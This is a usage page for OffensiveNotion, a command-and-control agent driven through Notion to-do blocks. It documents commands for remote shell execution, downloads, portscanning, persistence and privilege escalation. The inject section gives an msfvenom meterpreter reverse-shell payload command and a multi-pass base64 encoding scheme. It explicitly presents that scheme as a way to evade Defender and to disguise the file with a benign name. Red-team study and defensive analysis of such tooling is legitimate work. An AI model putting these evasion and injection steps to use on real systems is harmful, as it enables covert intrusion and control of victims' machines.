Once an agent has checked in to your listener page and you have a session on the target, how do you interact with it?

## Basic Command Usage
All agent commands are interpreted and executed by using this syntax on the agent session page:

![image](https://user-images.githubusercontent.com/6811816/155021780-9eaf7454-89ee-479f-9860-98fccc058911.png)

The `todo` item has no 🎯 icon, so will not yet be executed by the agent.

That means that from the agent's page, make a To-Do block (use the keyboard shortcut `/todo` and select from the list), then enter your command, then add the 🎯 emoji at the end. The agent identifies a to-do block with a target emoji in it as a command to execute on the host.

Once a command is executed, the to-do block is checked and the output is added to the page in a code block:

![image](https://user-images.githubusercontent.com/6811816/155021950-df43bfbc-dd21-4503-b35f-dfce0a6b8f65.png)

If you want to rerun the same command, uncheck the box and it will run at the next check-in!

![image](https://user-images.githubusercontent.com/6811816/155022003-c4e70715-bd4e-4b0e-9558-4a7efbfd2de0.png)

![image](https://user-images.githubusercontent.com/6811816/155022025-337ca0a8-e72b-4ea3-87ff-ac7ff8dfab91.png)

**Note:** the agent only interprets a to-do block as a command if it is in the outer-most section of the page. So if your command is not running, try hitting escape until the to-do block is sitting furthest to the left on the page. If you put a to-do block as a child of another block on the page, the agent will not interpret it:

![image](https://user-images.githubusercontent.com/6811816/155022072-098f032a-6ab5-4950-9df5-76a330eeb10a.png)

The indendation denotes the second command is actually a child of the first, and won't be executed.

![image](https://user-images.githubusercontent.com/6811816/155022138-6916c725-86e5-451b-8004-fadae5867cc8.png)

There we go.

# Commands
These are all of the available commands for the agent, what they do, their usage, and some examples.

## `cd`
**Usage:** `cd [dir]`

**Description:** Changes directory without invoking the shell. Relative paths are accepted.

**Options:**

**Examples:**

![image](https://user-images.githubusercontent.com/6811816/155022432-6c539989-1f1b-432c-a4bf-9c7e93315a9f.png)


## `download`
**Usage:** `download [url] [[path]]` 

**Description:** Downloads file from a url. If `[path]` is provided, that is where the file will be written, if it can be. If `[path]` is not provided, the final component of the URI will be used as the filename.

**Options:**

**Examples:**

![image](https://user-images.githubusercontent.com/6811816/155026225-eb0eb0af-1647-430b-b041-68a935a74ce6.png)

Don't forget to remove the auto-generated link from the URL, or OffensiveNotion won't be able to parse it.

![image](https://user-images.githubusercontent.com/6811816/155026344-9d3376e1-cfea-408f-bec6-cf59f373ade3.png)

![image](https://user-images.githubusercontent.com/6811816/155026371-fb037c24-2b4c-4d2b-b023-390866a43cc5.png)

Hey look! There it is.

## `elevate`
**Usage:** `elevate [method] [[params]]`

**Description:** Attempt to elevate permissions using the designated `method`. Available methods depend on platform.

**Options:**

**Examples:**

## `getprivs`
**Usage:**

**Description:**

**Options:**

**Examples:**

## `inject` (Windows Only)
**Usage:** `inject [url] [pid] [b64_iterations]`

**Description:** Injects shellcode into the given PID using process injection (`CreateRemoteThread`). The shellcode is downloaded from `[url]` and injected into the given `[pid]`. The command expects a file of comma-separated hex values, encoded in base64 `[b64_iterations]` number of times. This technique allows the shellcode to bypass Defender detections quite effectively.

An example process for creating the file might be:

```bash
# Create the payload
msfvenom -p x64/windows/meterpreter_reverse_tcp -f csharp -o payload.cs LHOST=<your listener> LPORT=<listening port>
```
Then remove any characters that are not `0xNN` or `,`. Save this as a new file, like `note.txt` or something else benign-looking.

```bash
# Remove unwanted characters
sed -i "s/[^0x0-9]//g" payload.cs > note.txt
```
Then encode the data `[b64_iterations]` number of times.

```bash
# Encode the data (-w 0 keeps newlines out). Here we'll do 3 times
base64 -w 0 note.txt | base64 -w 0 | base64 -w 0 > note_encoded.txt
```
The payload can then be hosted anywhere you like, including on a Notion page!

**Options:**

**Examples:**

## `persist`
**Usage:** `persist [method] [[params]]`

**Description:** Gain persistence via a number of different `method`s. Available techniques vary depending on platform.

**Options:**

Examples:

## `portscan`
**Usage:** `portscan [IP/CIDR] [allport (true/false)] [concurrency] [timeout]`

**Description:** Initiates a rapid TCP portscan for a single target IP, or a CIDR-notated subnet.

**Options:**

**Examples:**

* Scan common ports on a `/24` subnet: `portscan 192.168.1.0/24 false 10 0`
* Scan all ports on a single target, slowing down the scanner: `portscan 192.168.1.12 true 10 5`

## `ps`
**Usage:** `ps`

**Description:** Lists processes. Returns the PID and process name of each discovered process. This command does not use the shell.

**Options:**

**Examples:**

## `pwd`
**Usage:**

**Description:**

**Options:**

**Examples:**

## `runas`
**Usage:**

**Description:**

**Options:**

**Examples:**

## `save`
**Usage:**

**Description:**

**Options:**

**Examples:**

## `shell`
**Usage:** `shell [command] `

**Description:** Executes the given shell command. Output or error will be returned. On Linux, executes the command by calling `/bin/bash`. On Windows, executes the command by calling `cmd.exe`

**Options:**

**Examples:**

## `shutdown`
**Usage:** `shutdown`

**Description:** Shuts down the agent. Stops the agent process on the host. No further commands can be issued to the agent.

**Options:**

**Examples:**

## `sleep`
**Usage:**

**Description:**

**Options:**

**Examples:**
